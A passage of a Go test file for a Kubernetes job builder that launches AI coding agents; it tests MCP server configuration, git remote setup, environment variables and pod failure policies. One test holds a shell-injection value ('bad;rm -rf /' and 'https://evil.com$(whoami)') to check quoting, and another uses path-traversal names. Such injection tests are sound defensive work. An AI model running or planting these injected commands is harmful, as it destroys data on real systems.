func TestBuildJob_AgentConfigMCPServersAlwaysLoad(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-always-load",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name:       "memory",
				Type:       "stdio",
				Command:    "mcp-server-qdrant",
				AlwaysLoad: true,
			},
			{
				Name: "github",
				Type: "http",
				URL:  "https://api.githubcopilot.com/mcp/",
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var mcpJSON string
	for _, env := range job.Spec.Template.Spec.Containers[0].Env {
		if env.Name == "KELOS_MCP_SERVERS" {
			mcpJSON = env.Value
		}
	}
	if mcpJSON == "" {
		t.Fatal("Expected KELOS_MCP_SERVERS env var to be set")
	}

	var parsed struct {
		MCPServers map[string]map[string]json.RawMessage `json:"mcpServers"`
	}
	if err := json.Unmarshal([]byte(mcpJSON), &parsed); err != nil {
		t.Fatalf("Failed to parse KELOS_MCP_SERVERS JSON: %v", err)
	}

	if got := string(parsed.MCPServers["memory"]["alwaysLoad"]); got != "true" {
		t.Errorf("Expected memory alwaysLoad true, got %q", got)
	}
	if raw, ok := parsed.MCPServers["github"]["alwaysLoad"]; ok {
		t.Errorf("Expected github to omit alwaysLoad, got %s", raw)
	}
}

func TestBuildJob_AgentConfigMCPServersWithHTTPHeaders(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-headers",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name:    "secure-api",
				Type:    "http",
				URL:     "https://mcp.example.com/mcp",
				Headers: map[string]string{"Authorization": "Bearer token123"},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	var mcpJSON string
	for _, env := range container.Env {
		if env.Name == "KELOS_MCP_SERVERS" {
			mcpJSON = env.Value
		}
	}
	if mcpJSON == "" {
		t.Fatal("Expected KELOS_MCP_SERVERS env var to be set")
	}

	var parsed struct {
		MCPServers map[string]struct {
			Headers map[string]string `json:"headers"`
		} `json:"mcpServers"`
	}
	if err := json.Unmarshal([]byte(mcpJSON), &parsed); err != nil {
		t.Fatalf("Failed to parse KELOS_MCP_SERVERS JSON: %v", err)
	}

	secureAPI, ok := parsed.MCPServers["secure-api"]
	if !ok {
		t.Fatal("Expected 'secure-api' MCP server entry")
	}
	if secureAPI.Headers["Authorization"] != "Bearer token123" {
		t.Errorf("Expected Authorization header, got %v", secureAPI.Headers)
	}
}

func TestBuildJob_AgentConfigMCPServersWithPluginsAndAgentsMD(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-full",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD",
		Plugins: []kelos.PluginSpec{
			{
				Name: "tools",
				Skills: []kelos.SkillDefinition{
					{Name: "deploy", Content: "Deploy content"},
				},
			},
		},
		MCPServers: []kelos.MCPServerSpec{
			{
				Name: "github",
				Type: "http",
				URL:  "https://api.githubcopilot.com/mcp/",
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// All three should be set: KELOS_AGENTS_MD, KELOS_PLUGIN_DIR, KELOS_MCP_SERVERS.
	if envMap["KELOS_AGENTS_MD"] != "Follow TDD" {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Follow TDD", envMap["KELOS_AGENTS_MD"])
	}
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}
	if envMap["KELOS_MCP_SERVERS"] == "" {
		t.Error("Expected KELOS_MCP_SERVERS to be set")
	}

	// Should have plugin volume and init container.
	if len(job.Spec.Template.Spec.Volumes) != 2 {
		t.Errorf("Expected 2 volumes (plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Errorf("Expected 1 init container (plugin-setup), got %d", len(job.Spec.Template.Spec.InitContainers))
	}
}

func TestBuildJob_AgentConfigMCPServersCodex(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-codex",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "openai-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name: "github",
				Type: "http",
				URL:  "https://api.githubcopilot.com/mcp/",
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	foundMCP := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MCP_SERVERS" {
			foundMCP = true
		}
	}
	if !foundMCP {
		t.Error("Expected KELOS_MCP_SERVERS env var to be set for codex")
	}
}

func TestBuildJob_AgentConfigMCPServersGemini(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-gemini",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "gemini-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name: "github",
				Type: "http",
				URL:  "https://api.githubcopilot.com/mcp/",
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	foundMCP := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MCP_SERVERS" {
			foundMCP = true
		}
	}
	if !foundMCP {
		t.Error("Expected KELOS_MCP_SERVERS env var to be set for gemini")
	}
}

func TestBuildJob_AgentConfigMCPServersEmptyName(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-empty-name",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{
				Name: "",
				Type: "http",
				URL:  "https://example.com/mcp",
			},
		},
	}

	_, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected Build() to fail for empty MCP server name, got nil")
	}
	if !strings.Contains(err.Error(), "MCP server name is empty") {
		t.Errorf("Expected empty name error, got: %v", err)
	}
}

func TestBuildJob_AgentConfigMCPServersDuplicateName(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-mcp-dup",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		MCPServers: []kelos.MCPServerSpec{
			{Name: "github", Type: "http", URL: "https://api.githubcopilot.com/mcp/"},
			{Name: "github", Type: "sse", URL: "https://other.example.com/sse"},
		},
	}

	_, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected Build() to fail for duplicate MCP server name, got nil")
	}
	if !strings.Contains(err.Error(), "duplicate MCP server name") {
		t.Errorf("Expected duplicate name error, got: %v", err)
	}
}

func TestBuildJob_AgentConfigMCPServerNamePathTraversal(t *testing.T) {
	tests := []struct {
		name       string
		mcpName    string
		wantErrStr string
	}{
		{"slash in name", "foo/bar", "contains path separator"},
		{"backslash in name", `foo\bar`, "contains path separator"},
		{"dot-dot", "..", "path traversal"},
		{"dot", ".", "path traversal"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			builder := NewJobBuilder()
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{
					Name:      "test-mcp-traversal",
					Namespace: "default",
				},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Fix issue",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
				},
			}
			agentConfig := &kelos.AgentConfigSpec{
				MCPServers: []kelos.MCPServerSpec{
					{Name: tt.mcpName, Type: "http", URL: "https://example.com/mcp"},
				},
			}
			_, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
			if err == nil {
				t.Fatal("Expected Build() to fail, got nil")
			}
			if !strings.Contains(err.Error(), tt.wantErrStr) {
				t.Errorf("Expected error containing %q, got: %v", tt.wantErrStr, err)
			}
		})
	}
}

func TestBuildJob_KelosBaseBranchSetWhenWorkspaceRefPresent(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-base-branch",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "develop",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	found := false
	for _, env := range container.Env {
		if env.Name == "KELOS_BASE_BRANCH" {
			found = true
			if env.Value != "develop" {
				t.Errorf("KELOS_BASE_BRANCH: expected %q, got %q", "develop", env.Value)
			}
		}
	}
	if !found {
		t.Error("Expected KELOS_BASE_BRANCH env var to be set when workspace.Ref is non-empty")
	}
}

func TestBuildJob_KelosBaseBranchAbsentWhenRefEmpty(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-base-branch-empty",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_BASE_BRANCH" {
			t.Error("KELOS_BASE_BRANCH should not be set when workspace.Ref is empty")
		}
	}
}

func TestBuildJob_KelosBaseBranchAbsentWithoutWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-base-branch-no-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_BASE_BRANCH" {
			t.Error("KELOS_BASE_BRANCH should not be set when workspace is nil")
		}
	}
}

func TestBuildJob_WorkspaceWithOneRemote(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-one-remote",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/org/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "private", URL: "https://github.com/user/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var remoteSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "remote-setup" {
			remoteSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if remoteSetup == nil {
		t.Fatal("Expected remote-setup init container")
	}

	script := remoteSetup.Command[2]
	if !strings.Contains(script, "git remote add 'private' 'https://github.com/user/repo.git'") {
		t.Errorf("Expected script to add quoted private remote, got %q", script)
	}

	if *remoteSetup.SecurityContext.RunAsUser != ClaudeCodeUID {
		t.Errorf("Expected RunAsUser %d, got %d", ClaudeCodeUID, *remoteSetup.SecurityContext.RunAsUser)
	}
}

func TestBuildJob_WorkspaceWithMultipleRemotes(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-multi-remote",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/org/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "private", URL: "https://github.com/user/repo.git"},
			{Name: "downstream", URL: "https://github.com/vendor/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var remoteSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "remote-setup" {
			remoteSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if remoteSetup == nil {
		t.Fatal("Expected remote-setup init container")
	}

	script := remoteSetup.Command[2]
	if !strings.Contains(script, "git remote add 'private' 'https://github.com/user/repo.git'") {
		t.Errorf("Expected script to add quoted private remote, got %q", script)
	}
	if !strings.Contains(script, "git remote add 'downstream' 'https://github.com/vendor/repo.git'") {
		t.Errorf("Expected script to add quoted downstream remote, got %q", script)
	}
}

func TestBuildJob_WorkspaceWithNoRemotesNoRemoteSetupContainer(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-remotes",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/org/repo.git",
		Ref:  "main",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	for _, c := range job.Spec.Template.Spec.InitContainers {
		if c.Name == "remote-setup" {
			t.Error("Expected no remote-setup init container when remotes is empty")
		}
	}
}

func TestBuildJob_RemoteSetupOrderingWithBranchSetup(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-remote-order",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Work on feature",
			Branch: "feature-x",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/org/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "private", URL: "https://github.com/user/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainers := job.Spec.Template.Spec.InitContainers
	nameOrder := make([]string, len(initContainers))
	for i, c := range initContainers {
		nameOrder[i] = c.Name
	}

	cloneIdx, remoteIdx, branchIdx := -1, -1, -1
	for i, name := range nameOrder {
		switch name {
		case "git-clone":
			cloneIdx = i
		case "remote-setup":
			remoteIdx = i
		case "branch-setup":
			branchIdx = i
		}
	}

	if cloneIdx < 0 || remoteIdx < 0 || branchIdx < 0 {
		t.Fatalf("Expected git-clone, remote-setup, branch-setup; got %v", nameOrder)
	}
	if !(cloneIdx < remoteIdx && remoteIdx < branchIdx) {
		t.Errorf("Expected ordering git-clone < remote-setup < branch-setup, got %v", nameOrder)
	}
}

func TestBuildJob_RemoteSetupQuotesShellMetacharacters(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-remote-injection",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Do work",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/org/repo.git",
		Remotes: []kelos.GitRemote{
			{Name: "bad;rm -rf /", URL: "https://evil.com$(whoami)"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	var remoteSetup *corev1.Container
	for i := range job.Spec.Template.Spec.InitContainers {
		if job.Spec.Template.Spec.InitContainers[i].Name == "remote-setup" {
			remoteSetup = &job.Spec.Template.Spec.InitContainers[i]
			break
		}
	}
	if remoteSetup == nil {
		t.Fatal("Expected remote-setup init container")
	}

	script := remoteSetup.Command[2]
	expected := "git remote add 'bad;rm -rf /' 'https://evil.com$(whoami)'"
	if !strings.Contains(script, expected) {
		t.Errorf("Expected shell metacharacters to be single-quoted:\nwant substring: %s\ngot script: %s", expected, script)
	}
}

func TestBuildJob_WorkspaceWithUpstreamRemoteInjectsEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-upstream-env",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/my-fork/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "upstream", URL: "https://github.com/upstream-org/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mainContainer := job.Spec.Template.Spec.Containers[0]
	found := false
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_UPSTREAM_REPO" {
			found = true
			if env.Value != "upstream-org/repo" {
				t.Errorf("KELOS_UPSTREAM_REPO = %q, want %q", env.Value, "upstream-org/repo")
			}
			break
		}
	}
	if !found {
		t.Error("Expected KELOS_UPSTREAM_REPO env var on main container")
	}
}

func TestBuildJob_WorkspaceWithNonUpstreamRemoteNoEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-upstream-env",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/my-fork/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "other", URL: "https://github.com/other-org/repo.git"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mainContainer := job.Spec.Template.Spec.Containers[0]
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_UPSTREAM_REPO" {
			t.Errorf("Expected no KELOS_UPSTREAM_REPO env var, but found value %q", env.Value)
		}
	}
}

func TestBuildJob_WorkspaceWithInvalidUpstreamRemoteNoEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-invalid-upstream",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/my-fork/repo.git",
		Ref:  "main",
		Remotes: []kelos.GitRemote{
			{Name: "upstream", URL: "not-a-valid-url"},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	mainContainer := job.Spec.Template.Spec.Containers[0]
	for _, env := range mainContainer.Env {
		if env.Name == "KELOS_UPSTREAM_REPO" {
			t.Errorf("Expected no KELOS_UPSTREAM_REPO for invalid URL, but found value %q", env.Value)
		}
	}
}

func TestBuildJob_TaskSpawnerLabelInjectsEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-spawner-env",
			Namespace: "default",
			Labels: map[string]string{
				"kelos.dev/taskspawner": "kelos-workers",
			},
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	found := false
	for _, env := range container.Env {
		if env.Name == "KELOS_TASKSPAWNER" {
			found = true
			if env.Value != "kelos-workers" {
				t.Errorf("KELOS_TASKSPAWNER: expected %q, got %q", "kelos-workers", env.Value)
			}
		}
	}
	if !found {
		t.Error("Expected KELOS_TASKSPAWNER env var to be set when label is present")
	}
}

func TestBuildJob_NoTaskSpawnerLabelNoEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-spawner-env",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_TASKSPAWNER" {
			t.Errorf("Expected no KELOS_TASKSPAWNER env var when label is absent, but found value %q", env.Value)
		}
	}
}

func TestBuildJob_PodFailurePolicyUnsetByDefault(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-pod-failure-policy",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	if *job.Spec.BackoffLimit != 1 {
		t.Errorf("Expected BackoffLimit 1, got %d", *job.Spec.BackoffLimit)
	}

	if job.Spec.PodFailurePolicy != nil {
		t.Fatalf("Expected PodFailurePolicy to be unset, got %#v", job.Spec.PodFailurePolicy)
	}
}

func TestBuildJob_PodFailurePolicyOverride(t *testing.T) {
	builder := NewJobBuilder()
	policy := &batchv1.PodFailurePolicy{
		Rules: []batchv1.PodFailurePolicyRule{
			{
				Action: batchv1.PodFailurePolicyActionIgnore,
				OnPodConditions: []batchv1.PodFailurePolicyOnPodConditionsPattern{
					{
						Type:   corev1.DisruptionTarget,
						Status: corev1.ConditionTrue,
					},
				},
			},
			{
				Action: batchv1.PodFailurePolicyActionFailJob,
				OnExitCodes: &batchv1.PodFailurePolicyOnExitCodesRequirement{
					Operator: batchv1.PodFailurePolicyOnExitCodesOpNotIn,
					Values:   []int32{0},
				},
			},
		},
	}
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-pod-failure-policy",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:             AgentTypeClaudeCode,
			Prompt:           "Hello",
			PodFailurePolicy: policy,
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	if job.Spec.PodFailurePolicy == nil {
		t.Fatal("Expected PodFailurePolicy to be set")
	}

	rules := job.Spec.PodFailurePolicy.Rules
	if len(rules) != 2 {
		t.Fatalf("Expected 2 PodFailurePolicy rules, got %d", len(rules))
	}

	// Rule 1: DisruptionTarget -> Ignore (do not consume the backoff budget)
	if rules[0].Action != batchv1.PodFailurePolicyActionIgnore {
		t.Errorf("Expected first rule action Ignore, got %s", rules[0].Action)
	}
	if len(rules[0].OnPodConditions) != 1 {
		t.Fatalf("Expected 1 pod condition pattern in first rule, got %d", len(rules[0].OnPodConditions))
	}
	if rules[0].OnPodConditions[0].Type != corev1.DisruptionTarget {
		t.Errorf("Expected first rule condition type DisruptionTarget, got %s", rules[0].OnPodConditions[0].Type)
	}
	if rules[0].OnPodConditions[0].Status != corev1.ConditionTrue {
		t.Errorf("Expected first rule condition status True, got %s", rules[0].OnPodConditions[0].Status)
	}

	// Rule 2: non-zero exit codes -> FailJob (no retry on app crash)
	if rules[1].Action != batchv1.PodFailurePolicyActionFailJob {
		t.Errorf("Expected second rule action FailJob, got %s", rules[1].Action)
	}
	if rules[1].OnExitCodes == nil {
		t.Fatal("Expected second rule to have OnExitCodes")
	}
	if rules[1].OnExitCodes.Operator != batchv1.PodFailurePolicyOnExitCodesOpNotIn {
		t.Errorf("Expected exit codes operator NotIn, got %s", rules[1].OnExitCodes.Operator)
	}
	if len(rules[1].OnExitCodes.Values) != 1 || rules[1].OnExitCodes.Values[0] != 0 {
		t.Errorf("Expected exit codes values [0], got %v", rules[1].OnExitCodes.Values)
	}
}

func TestBuildJob_PodFailurePolicyFailIndexRejected(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-pod-failure-policy-fail-index",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			PodFailurePolicy: &batchv1.PodFailurePolicy{
